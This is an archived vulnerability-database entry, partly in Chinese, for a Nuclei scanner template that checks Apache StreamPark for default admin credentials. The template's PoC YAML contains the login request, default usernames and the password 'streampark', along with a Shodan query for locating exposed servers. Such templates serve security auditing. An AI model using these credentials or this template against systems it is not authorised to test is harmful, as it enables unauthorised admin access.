---
title: 'apache-streampark-default-login: Apache Streampark - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Streampark
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-streampark-default-login.yaml
biupoc_url: https://poc.biu.life/ti/qkOR1EKQ8RVUxrWw-EXEl3Ol5vsRlNbtgIRkpMB7NdhLdLSUBwWxoMz29aGHmMRiMCg1JUSucl-g4p0OB3Wh4DjsuO9oShoywLQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/apache-streampark-default-login.yaml
- https://s4e.io/tools/apache-streampark-default-login-scanner
- https://streampark.apache.org/docs/development/development/
- https://streampark.apache.org/docs/framework/quick-start/
- https://github.com/projectdiscovery/nuclei-templates
- https://cybersecuritynews.com/apache-streampark-vulnerability/
---

# apache-streampark-default-login: Apache Streampark - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qkOR1EKQ8RVUxrWw-EXEl3Ol5vsRlNbtgIRkpMB7NdhLdLSUBwWxoMz29aGHmMRiMCg1JUSucl-g4p0OB3Wh4DjsuO9oShoywLQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Streampark
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Streampark server enables default admin credentials. An attacker can execute unauthorized operations.

## PoC

```yaml
id: apache-streampark-default-login

info:
  name: Apache Streampark - Default Login
  author: icarot
  severity: high
  description: |
    Apache Streampark server enables default admin credentials. An attacker can execute unauthorized operations.
  reference:
    - https://github.com/apache/streampark
  classification:
    cpe: cpe:2.3:a:apache:streampark:*:*:*:*:*:*:*:*
  metadata:
    max-request: 4
    vendor: apache
    product: streampark
    shodan-query: title:"Apache StreamPark"
  tags: apache,streampark,default-login,vuln

http:
  - raw:
      - |
        POST /passport/signin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded;charset=UTF-8

        password={{password}}&username={{username}}&loginType=PASSWORD

    attack: pitchfork
    payloads:
      username:
        - admin
        - test1
        - test2
        - test3
      password:
        - streampark

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "userId\":", "username\":", "token\":", "expire\":")'
        condition: and
# digest: 4a0a0047304502203b2d729dea1a8aec5590d8d7f590426877441d8dcb010807b6eb9aafaf875452022100f47ec9cb1355235658c04ac2a6694edfa8abd3c3c6c1d2cdf472998ab247a776:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-streampark-default-login-apache-streampark-default-login.yaml`](../../pocs/2025/2025_apache-streampark-default-login-apache-streampark-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-streampark-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/apache-streampark-default-login.yaml
- https://s4e.io/tools/apache-streampark-default-login-scanner
- https://streampark.apache.org/docs/development/development/
- https://streampark.apache.org/docs/framework/quick-start/
- https://github.com/projectdiscovery/nuclei-templates
- https://cybersecuritynews.com/apache-streampark-vulnerability/
